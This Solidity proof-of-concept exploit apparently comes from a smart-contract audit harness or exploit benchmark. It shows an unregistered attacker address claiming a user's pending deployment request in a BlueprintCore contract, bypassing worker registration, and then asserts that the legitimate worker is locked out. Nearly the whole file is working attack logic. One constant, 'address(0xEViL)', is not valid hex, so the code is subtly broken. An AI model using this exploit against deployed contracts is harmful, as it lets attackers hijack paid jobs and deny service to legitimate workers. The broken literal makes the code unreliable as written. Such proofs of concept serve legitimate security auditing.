// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L11_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    address internal constant ATTACKER = address(0xEViL);

    function _setupWorker() internal {
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey("legit-worker-pubkey");
    }

    function _makeRequest(bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(USER);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server.example.com");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Realistic state: a registered worker and a user with a pending deployment request
        _setupWorker();
        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 pidB = bytes32(uint256(0xB2));
        bytes32 reqA = _makeRequest(pidA);
        bytes32 reqB = _makeRequest(pidB);

        // Baseline: legitimate worker can claim a pending deployment request
        vm.startPrank(workerAddress);
        bool okBefore = _probe(
            "claimDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidA, reqA))
        );
        vm.stopPrank();
        assertTrue(okBefore, "worker could not claim before attack");

        // Attack: unregistered attacker EOA claims the second pending request (no payment, no registration)
        vm.startPrank(ATTACKER);
        bool okBypass = _bypass(
            "unregisteredWorkerClaimsDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        vm.stopPrank();
        assertTrue(okBypass, "unregistered attacker could not hijack deployment request");

        // Attacker is now the assigned worker
        (BlueprintCore.Status st, address assigned) = blueprint.requestDeploymentStatus(reqB);
        assertEq(uint8(st), uint8(BlueprintCore.Status.Pickup), "request not picked up");
        assertEq(assigned, ATTACKER, "attacker is not the assigned worker");

        // DoS: the legitimate worker can no longer claim that request
        vm.startPrank(workerAddress);
        bool okAfter = _probe(
            "claimDeployment",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pidB, reqB))
        );
        vm.stopPrank();
        assertFalse(okAfter, "legitimate worker still able to claim hijacked request");
    }
}
```